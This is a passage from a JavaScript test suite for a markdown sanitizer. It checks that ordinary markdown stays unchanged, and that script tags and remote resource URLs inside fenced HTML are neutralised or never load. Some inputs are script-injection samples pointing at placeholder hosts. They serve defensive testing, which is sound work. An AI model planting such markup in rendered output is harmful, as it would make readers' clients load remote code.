			"**[文档](https://a.b/c)**：`![图](https://a.b/c.png)`",
			"详见[https://a.b/c](https://a.b/c)的`<iframe>`说明",
			"[a [b] c](https://a.b/c)：`<iframe>`",
			"| Seite | Tag |\n|---|---|\n| [文档](https://a.b/c)`<iframe>` | b |",
			"[the docs](https://a.b/c)—`<iframe>` is blocked.",
			"- [MDN](https://a.b/c)/`<style>`",
			"[`<script>`](https://a.b/script)/[`<style>`](https://a.b/style)",
			"[the guide](https://a.b/c_(d))'s `<iframe>` page, and [this one](<https://a.b/c d> \"with a title\"):`<img>`",
			"[1]: https://en.wikipedia.org/wiki/Tag_(markup)\n\nWrite `<img src=\"https://a.b/c.png\">` as in [1].",
			// Tables with one column.
			"| Tag |\n|---|\n| `<iframe>` |\n| `![a](https://a.b/c.png)` |",
			"Tag\n:--\n`<iframe>`\n`<img src=\"https://a.b/c.png\">`",
			// The marks of a code block that open none.
			"| ``` | a code block |\n|---|---|\n| ~~~ | a code block too |",
			"| Marks | What |\n|---|---|\n| ``` | a code block |\n| ```` ``` ```` | the marks themselves |",
			"- **```** – a code block\n- **~~~** – the same",
			'"```" on a line of its own starts a code block.',
			"(```) starts a code block, and → ``` ends it.",
			"„```“ beginnt einen Block.",
			"## The marks ``` and what they do",
			// Folders called "style" beside prices and scripts full of "$".
			`Copy it to C:\\inetpub\\site\\style\\ first:\n\n${F}powershell\n$src = "a"; Copy-Item $src $target\n${F}`,
			`${F}bash\necho $A $B\n${F}\n\nThen open C:\\site\\style\\ and look.`,
			`Set the source:\n\n${F}powershell\n$src = "a"\n${F}\n\nCopy the theme to C:\\inetpub\\site\\style\\ and run:\n\n${F}powershell\nCopy-Item $src .\n${F}`,
			`${F}sql\nCREATE FUNCTION f() RETURNS int AS $$ SELECT 1 $$ LANGUAGE sql;\n${F}\n\nSave it in C:\\db\\style\\f.sql.`,
			`${F}bash\nkill -9 $$\n${F}\n\nThen open C:\\site\\style\\ and look.`,
			"Set `$src` first, then copy to C:\\site\\style\\ and run `$go`.",
			"It costs $20 or $35 and goes to C:\\Tools\\Style\\themes.",
			"With $a+b$ in it, the file is C:\\Fonts\\unicode\\a.ttf.",
		]) {
			expect(forDrawing(text), text).toBe(text);
			expect(safeMarkdown(text), text).toBe(text);
		}
	});

	it("a bracket that is never closed does not make the code a page further down doubtful, one that may be a definition does", () => {
		const code = `${F}html\n<script src="https://a.b/c.js"></script>\n${F}`;
		const long = Array.from({ length: 90 }, (_, i) => `This is paragraph ${i} of a long answer about intervals and their ends.`).join("\n\n");
		expect(long.length).toBeGreaterThan(4000);
		const half = `[0, 1) is half open, and so is this one.\n\n${long}\n\n${code}`;
		expect(forDrawing(half)).toBe(half);
		// Here the bracket could be the name of a link that ends far below: nothing after it is certain.
		expect(forDrawing(`${half}\n\n]: https://a.b`)).toContain("< script");
	});

	it("very many empty lines in an item are no reason to give up", () => {
		const text = `- a <b>\n${"\n".repeat(150_000)}  b`;
		expect(safeMarkdown(text)).toBe(text);
	});

	it("also when it is read again with every part that arrives", () => {
		const whole = `Here is the code:\n\n${F}js\nconst a = \`<img src="\${b}">\`;\n${F}\n\nand a [link](https://example.com/a), \`c <d>\`, **bold** and:\n\n1. one\n   ${F}html\n   <div style="background:url(https://example.com/a)">\n   ${F}\n2. two\n`;
		for (let n = 0; n <= whole.length; n++) {
			const drawn = forDrawing(whole.slice(0, n));
			// Half a tag or fence can look like something else for a moment, but nothing gets lost.
			expect(drawn.replace(/text /g, "").replace(/< (?=[a-z/])/g, "<").replace(/[\s\u200b]/g, "").length, String(n)).toBeGreaterThanOrEqual(whole.slice(0, n).replace(/\s/g, "").length);
			expect(whatWouldLoad(drawn), String(n)).toEqual([]);
		}
		expect(forDrawing(whole)).toBe(whole);
	});
});
